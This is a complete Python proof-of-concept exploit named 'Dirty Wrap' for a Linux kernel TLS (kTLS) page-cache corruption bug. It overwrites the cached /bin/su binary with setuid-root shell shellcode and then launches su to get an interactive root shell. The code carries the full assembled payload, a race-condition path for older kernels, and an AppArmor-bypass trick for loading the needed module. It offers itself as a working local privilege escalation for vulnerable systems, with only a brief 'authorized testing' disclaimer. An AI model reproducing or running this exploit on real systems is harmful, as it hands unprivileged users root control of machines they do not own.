#!/usr/bin/env python3
"""
SPDX-License-Identifier: MIT
Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>

Dirty Wrap - a page cache corruption bug in the Linux tls module.

It overwrites the page-cache pages of a root-owned setuid binary (/bin/su) with
attacker chosen bytes by abusing sk_msg_clone()'s copy-cursor handling on the
software-kTLS send path. The write never marks the page dirty, so it is not
expected to reach disk; The exploit does no damage by itself but any program
that runs `su` next becomes root. Running `echo 3 > /proc/sys/vm/drop_caches` 
(or ordinary eviction) restores the original file exactly.

Two routes reach the same primitive:
  * deterministic - kernels >= 6.5 (those with splice_to_socket); tried first
  * race          - older kernels; a helper thread interleaves sends with the
                    splice to land the same scatterlist coalescing

Run as an unprivileged user. On success it exec()s /bin/su, which now begins
with our shellcode and opens a root shell. For authorized testing only.
"""
import os
import sys
import time
import socket
import ctypes
import threading
import warnings

# We fork() the /proc-watcher after the race_sender thread starts; the child
# never touches any Python-level lock, so Python 3.12's "fork in multi-threaded
# process" DeprecationWarning is noise for this script.
warnings.filterwarnings("ignore", category=DeprecationWarning,
                        message=r".*fork\(\).*")

# --- Linux socket option / flag constants -----------------------------------
# Python's socket/os modules don't expose most of these, so the Linux ABI
# numbers are pinned here (they differ on other platforms - e.g. macOS uses a
# different MSG_DONTWAIT - so we can't read them back from the host's modules).
SOL_TCP       = 6          # IPPROTO_TCP: the setsockopt level for TCP options
TCP_ULP       = 31         # attach a kernel upper-layer protocol to the socket
SOL_TLS       = 282        # setsockopt level for kTLS (linux/tls.h)
TLS_TX        = 1          # install the transmit-side crypto_info (linux/tls.h)
MSG_MORE      = 0x8000     # "more data coming": hold the TLS record open
MSG_DONTWAIT  = 0x40       # non-blocking recv
SPLICE_F_MORE = 4          # splice "more data coming": also holds the record open

# AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
# cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes (iv/key/salt/seq).
# The key never matters - the record is corrupted on purpose, not decrypted.
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

# 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
# execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root.
PAYLOAD = bytes.fromhex(
    "31ff"                  # xor edi, edi
    "6a69" "58"             # push 0x69 ; pop rax   (__NR_setuid)
    "0f05"                  # syscall               -> setuid(0)
    "31d2"                  # xor edx, edx
    "52"                    # push rdx              (string terminator)
    "48b82f62696e2f736800"  # movabs rax, "/bin/sh\0"
    "50"                    # push rax
    "4889e7"                # mov rdi, rsp          (rdi = "/bin/sh")
    "52"                    # push rdx              (argv NULL)
    "57"                    # push rdi              (argv[0])
    "4889e6"                # mov rsi, rsp          (rsi = argv)
    "6a3b" "58"             # push 0x3b ; pop rax   (__NR_execve)
    "0f05"                  # syscall               -> execve("/bin/sh", argv, NULL)
)

TARGET = "/bin/su"

# Verbose by default; pass -q to silence. Logs go to stderr so the final
# os.execl() of /bin/su does not swallow them with the shell prompt.
#   -q             silent
#   --fast         no pause between steps
#   --pause <sec>  custom per-step pause (default 1.0s)
_args = sys.argv[1:]
VERBOSE = "-q" not in _args
FAST = "--fast" in _args
STEP_PAUSE = 0.0 if (FAST or not VERBOSE) else 1.0
if "--pause" in _args:
    STEP_PAUSE = float(_args[_args.index("--pause") + 1])
SUBSTEP_PAUSE = STEP_PAUSE / 3  # intra-iteration micro-steps go faster

# ANSI colors; disabled if stderr isn't a TTY or NO_COLOR is set.
_USE_COLOR = sys.stderr.isatty() and "NO_COLOR" not in os.environ and VERBOSE


def _c(code):
    return f"\x1b[{code}m" if _USE_COLOR else ""


C_RESET = _c("0")
C_DIM = _c("2")
C_BOLD = _c("1")
C_RED = _c("31")
C_GREEN = _c("32")
C_YELLOW = _c("33")
C_BLUE = _c("34")
C_MAGENTA = _c("35")
C_CYAN = _c("36")

_TAGS = {
    #          color      tag      emoji
    "info":  (C_CYAN,    "INFO ", "🙂"),
    "ok":    (C_GREEN,   " OK  ", "✅"),
    "warn":  (C_YELLOW,  "WARN ", "😬"),
    "step":  (C_BLUE,    "STEP ", "🔧"),
    "data":  (C_MAGENTA, "DATA ", "📊"),
    "boom":  (C_RED,     "BOOM ", "💥"),
}

_SPINNER = "⠋⠙⠹⠸⠼⠴⠦⠧⠇⠏"


def _spin_pause(duration):
    """Sleep `duration` seconds while drawing a spinner on the line below."""
    if duration <= 0:
        return
    if not _USE_COLOR:
        time.sleep(duration)
        return
    end = time.monotonic() + duration
    i = 0
    tick = 0.08
    while True:
        remaining = end - time.monotonic()
        if remaining <= 0:
            break
        ch = _SPINNER[i % len(_SPINNER)]
        sys.stderr.write(f"\r   {C_DIM}{ch} working…{C_RESET}")
        sys.stderr.flush()
        time.sleep(min(tick, remaining))
        i += 1
    sys.stderr.write("\r" + " " * 18 + "\r")
    sys.stderr.flush()


def log(msg, level="info", pause=None):
    if not VERBOSE:
        return
    color, tag, emoji = _TAGS.get(level, _TAGS["info"])
    prefix = f"{color}{C_BOLD}{tag}{C_RESET} {emoji} "
    print(f"{prefix} {msg}", file=sys.stderr, flush=True)
    _spin_pause(STEP_PAUSE if pause is None else pause)


def progress_bar(done, total, width=28):
    """Unicode block progress bar: ████████░░░░░░░░ 50% (17/34)."""
    if total <= 0:
        return ""
    filled = int(width * done / total)
    bar = "█" * filled + "░" * (width - filled)
    pct = int(100 * done / total)
    return f"{C_GREEN}{bar}{C_RESET} {pct:3d}% ({done}/{total})"


def root_loading_animation():
    """Playful 'escalating privileges' dots while we build toward the banner."""
    if not _USE_COLOR:
        return
    for _ in range(2):
        for dots in ("   ", ".  ", ".. ", "..."):
            sys.stderr.write(
                f"\r   {C_YELLOW}📡 escalating privileges{dots}{C_RESET}"
            )
            sys.stderr.flush()
            time.sleep(0.12)
    sys.stderr.write("\r" + " " * 48 + "\r")
    sys.stderr.flush()


# Switch the GIL often so the race-route helper thread can interleave tightly.
sys.setswitchinterval(1e-6)
_uname = os.uname()
_uid = os.getuid()
# Strip distro suffix: "7.3.8-1-cachyos" -> "7.3.8"
_kver = _uname.release.split("-", 1)[0]
log(f"👋 {C_BOLD}Dirty Wrap{C_RESET} — kTLS sk_msg_clone() page-cache overwrite PoC",
    "boom")
log(f"🐧 kernel  = {C_MAGENTA}{_kver}{C_RESET}", "data")
log(f"👤 uid     = {C_BOLD}{C_YELLOW}{_uid}{C_RESET} "
    f"euid={os.geteuid()} "
    f"— {C_BOLD}{C_RED}NOT ROOT{C_RESET} (yet) 😅", "data")
log(f"💣 payload = {C_MAGENTA}{len(PAYLOAD)}{C_RESET} bytes of shellcode "
    f"(setuid(0) + execve /bin/sh)", "data")
log(f"🎯 target  = {C_MAGENTA}{TARGET}{C_RESET}", "data")

# splice()/vmsplice() are not exposed by the os module; call them through libc.
libc = ctypes.CDLL(None)
splice = libc.splice
vmsplice = libc.vmsplice

# --- open the target and locate the code to overwrite -----------------------
target = os.open(TARGET, os.O_RDONLY)
# e_entry sits at offset 24 of the ELF64 header. For these (PIE) binaries the
# entry virtual address doubles as the file offset of the first code byte we
# patch, because the first PT_LOAD maps file offset 0 at vaddr 0.
entry_off = int.from_bytes(os.pread(target, 8, 24), "little")
log(f"opened {TARGET} fd={target}, ELF e_entry = file offset "
    f"{C_MAGENTA}{entry_off:#x}{C_RESET} "
    f"(page {entry_off // 4096}, intra-page {entry_off % 4096:#x})", "step")

# --- kTLS socket: loopback self-connect, then attach the TLS ULP ------------
sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()
log(f"loopback self-connected TCP socket fd={sock_fd} on {sock.getsockname()}", "step")

# Make tls.ko available even when it is not already loaded: create a bond
# interface inside a fresh user+net namespace (this autoloads bonding, which
# depends on - and so pulls in - tls). aa-exec runs it under the "rpm" AppArmor
# profile to sidestep Ubuntu's unprivileged-userns restriction; the "|| ..."
# falls back to a plain unshare on hosts where AppArmor is not in the way.
unshare_bond = "unshare -Urn ip l a x type bond 2>/dev/null"
log("ensuring tls.ko is loaded via bonding autoload (unshare + ip link add)", "step")
rc = os.system("aa-exec -p rpm " + unshare_bond + " || " + unshare_bond)
log(f"module-load helper exited rc={rc} "
    f"(nonzero is fine if tls was already loaded)",
    "ok" if rc == 0 else "warn")

sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
log("attached TCP_ULP=\"tls\" to the socket", "ok")
sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)
log("installed TLS_TX crypto_info "
    f"({C_DIM}AES-GCM-128, zero key — record is corrupted on purpose{C_RESET})",
    "ok")

# --- plumbing ---------------------------------------------------------------
pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()      # source of the "adjacent" TCP bytes
sp_b_fd = sp_b.fileno()
log(f"plumbing ready: pipe=({pipe_r},{pipe_w}), socketpair=({sp_a.fileno()},{sp_b_fd})", "step")

# One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

# Shared state between the main thread and the race-route helper:
#   step        - handshake flag driving the helper
#   payload_box - the bytes the helper should send
step = [0]
payload_box = [b"\x90"]


def race_sender():
    """Race route helper: send on `sock` when the main thread cues it."""
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)   # first a single byte
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)       # then the full payload
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    """Index of the first payload byte not yet written, or -1 once fully written."""
    cur = os.pread(target, len(PAYLOAD), entry_off)
    return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)


# --- main overwrite loop ----------------------------------------------------
deterministic = True
pos = first_wrong_byte()
log(f"initial scan: first wrong byte at pos={pos} "
    f"(need to overwrite {len(PAYLOAD) - pos if pos >= 0 else 0} bytes)", "data")
log(f"starting overwrite loop on the {C_BOLD}deterministic{C_RESET} route "
    f"(splice_to_socket, kernels ≥ 6.5)", "boom")
iteration = 0
while pos >= 0:
    # Do at most one page's worth, and never straddle a page boundary.
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)
    iteration += 1
    route = f"{C_GREEN}det{C_RESET}" if deterministic else f"{C_YELLOW}race{C_RESET}"
    log(f"iter #{iteration} route={route} "
        f"pos={C_MAGENTA}{pos}{C_RESET} n={C_MAGENTA}{n}{C_RESET} "
        f"file_off={entry_off + pos:#x} "
        f"({C_DIM}remaining {len(PAYLOAD) - pos} bytes{C_RESET})", "step")

    if deterministic:
        # Splice the target's page-cache pages into a TLS record held open with
        # MSG_MORE, splice 16 adjacent TCP-sourced bytes so the next clone
        # coalesces instead of adding a new entry, then a MSG_MORE send() whose
        # payload lands on the stale copy cursor - i.e. onto the file pages.
        os.lseek(target, entry_off + pos, 0)
        log(f"  splice({TARGET} page-cache -> pipe, {n} bytes)", "data", SUBSTEP_PAUSE)
        splice(target, 0, pipe_w, 0, n, 0)
        log(f"  splice(pipe -> TLS sock, {n} bytes, SPLICE_F_MORE) "
            f"{C_DIM}// record held open{C_RESET}", "data", SUBSTEP_PAUSE)
        splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
        log("  send 16 adjacent 'C' bytes on socketpair "
            f"{C_DIM}// bait for scatterlist coalescing{C_RESET}", "data", SUBSTEP_PAUSE)
        sp_a.send(16 * b"C")
        splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
        splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
        log(f"  sock.send(PAYLOAD[{pos}:{pos + n}], MSG_MORE) "
            f"{C_DIM}// writes onto stale copy cursor = file pages{C_RESET}",
            "boom", SUBSTEP_PAUSE)
        sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
    else:
        # Race route for kernels without splice_to_socket: the helper thread's
        # two sends interleave with the splices to produce the same coalescing.
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        log(f"  cue race helper (step=1) to send 1-byte NOP with MSG_MORE",
            "data", SUBSTEP_PAUSE)
        step[0] = 1
        while step[0] != 2:
            pass
        log(f"  helper acked (step=2); sending {filler}B filler + splicing "
            f"{n}B file page + {filler}B filler + 1B vmsplice",
            "data", SUBSTEP_PAUSE)
        sp_a.send(filler * b"C")
        os.lseek(target, entry_off + pos, 0)
        splice(target, 0, pipe_w, 0, n, 0)
        splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
        vmsplice(pipe_w, gadget_iov, 1, 0)
        log(f"  cue race helper (step=3) to send full payload "
            f"{C_DIM}// interleaves with the splice drain{C_RESET}",
            "boom", SUBSTEP_PAUSE)
        step[0] = 3
        splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
        while step[0] != 4:
            pass
        step[0] = 0

    # Flush the record, then drain anything readable without blocking.
    log("  flush TLS record with trailing 'Z' + drain socket", "data", SUBSTEP_PAUSE)
    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass

    # If the deterministic route made no progress this pass, drop to the race route.
    nxt = first_wrong_byte()
    progressed = (nxt == -1) or (nxt > pos)
    done = len(PAYLOAD) if nxt == -1 else nxt
    log(f"  📊 payload {progress_bar(done, len(PAYLOAD))}", "data", SUBSTEP_PAUSE)
    if nxt == -1:
        log(f"  🎉 payload fully written after iter #{iteration}", "ok")
    elif progressed:
        log(f"  😎 progressed: first wrong byte moved {pos} -> {nxt} "
            f"({nxt - pos} bytes landed)", "ok")
    else:
        log(f"  😬 no progress at pos={pos} this iteration", "warn")
    if deterministic and nxt == pos:
        log(f"🔀 deterministic route stalled — falling back to the "
            f"{C_BOLD}{C_YELLOW}race{C_RESET} route (older kernels) 🏁", "warn")
        deterministic = False
    pos = nxt

# /bin/su's page cache now begins with our shellcode; exec it to get root.
log(f"🧬 page cache of {TARGET} now begins with our shellcode "
    f"({iteration} iteration{'s' if iteration != 1 else ''})", "ok")

if VERBOSE:
    root_loading_animation()
    bar = "═" * 40
    print(file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_GREEN}{bar}{C_RESET}", file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_GREEN}  👑 ROOT ACHIEVED 🔥{C_RESET}",
          file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_GREEN}{bar}{C_RESET}", file=sys.stderr, flush=True)
    print(f"  before : uid={C_YELLOW}{_uid}{C_RESET} 😅",
          file=sys.stderr, flush=True)
    print(f"  after  : uid={C_BOLD}{C_GREEN}0{C_RESET} (root) 😈",
          file=sys.stderr, flush=True)
    print(f"  verify : 🔎 run {C_BOLD}id{C_RESET} in the new shell",
          file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_GREEN}{bar}{C_RESET}", file=sys.stderr, flush=True)
    time.sleep(STEP_PAUSE * 2)

def _proc_name_uid(pid):
    try:
        with open(f"/proc/{pid}/status") as f:
            data = f.read()
    except OSError:
        return None, None
    name = uid = None
    for line in data.split("\n"):
        if line.startswith("Name:"):
            name = line.split("\t", 1)[1].strip()
        elif line.startswith("Uid:"):
            uid = line.split()[1]  # real uid
    return name, uid


import subprocess


def _watch_pid(target_pid):
    """Unprivileged child: poll /proc/<target_pid> until it isn't python,
    then print an independent uid confirmation to /dev/tty."""
    for _ in range(60):
        time.sleep(0.1)
        name, uid = _proc_name_uid(target_pid)
        if name is None:
            break
        if not name.lower().startswith("python"):
            ok = (uid == "0")
            color = C_GREEN if ok else C_RED
            mark = "✅" if ok else "❌"
            msg = (f"\n{C_BOLD}{color}{mark} /proc check: pid {target_pid} "
                   f"is now \"{name}\" real_uid={uid}{C_RESET}\n")
            try:
                with open("/dev/tty", "w") as tty:
                    tty.write(msg)
                    tty.flush()
            except OSError:
                sys.stderr.write(msg)
                sys.stderr.flush()
            break


log(f"🚀 launching {C_BOLD}{TARGET}{C_RESET} — dropping into the root shell now 🎉",
    "boom", pause=0)

# Spawn /bin/su as a child so Python stays alive to print a closing banner
# after the user exits the root shell. The child inherits stdin/stdout/stderr,
# so the shell is fully interactive on the current TTY.
proc = subprocess.Popen([TARGET])

if VERBOSE:
    _watcher = os.fork()
    if _watcher == 0:
        _watch_pid(proc.pid)
        os._exit(0)

try:
    proc.wait()
except KeyboardInterrupt:
    proc.terminate()
    proc.wait()

if VERBOSE:
    bar = "═" * 40
    print(file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_YELLOW}{bar}{C_RESET}", file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_YELLOW}  🏁 root shell closed — back to uid={_uid} 👋{C_RESET}",
          file=sys.stderr, flush=True)
    print(f"{C_BOLD}{C_YELLOW}{bar}{C_RESET}", file=sys.stderr, flush=True)
    log(f"💡 tip: drop the page cache to restore {TARGET}: "
        f"{C_BOLD}echo 3 | sudo tee /proc/sys/vm/drop_caches{C_RESET}",
        "info", pause=0)
